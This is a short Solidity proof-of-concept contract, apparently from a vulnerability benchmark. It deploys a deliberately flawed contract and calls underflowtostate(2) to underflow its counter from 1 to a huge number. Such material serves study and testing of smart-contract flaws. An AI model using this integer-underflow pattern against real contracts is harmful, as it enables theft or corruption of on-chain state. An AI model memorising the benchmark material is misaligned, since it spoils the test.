pragma solidity ^0.4.24;

import "../dataset/arithmetic/overflow_single_tx.sol";

contract OverflowSingleTxAttack {
    IntegerOverflowSingleTransaction public victim;

    constructor() public {
        victim = new IntegerOverflowSingleTransaction();
    }

    // Trigger an underflow in the victim's state in a single transaction.
    // count starts at 1, subtracting 2 underflows to a huge number.
    function attack() public {
        victim.underflowtostate(2);
    }

    function victimCount() public view returns (uint256) {
        return victim.count();
    }
}
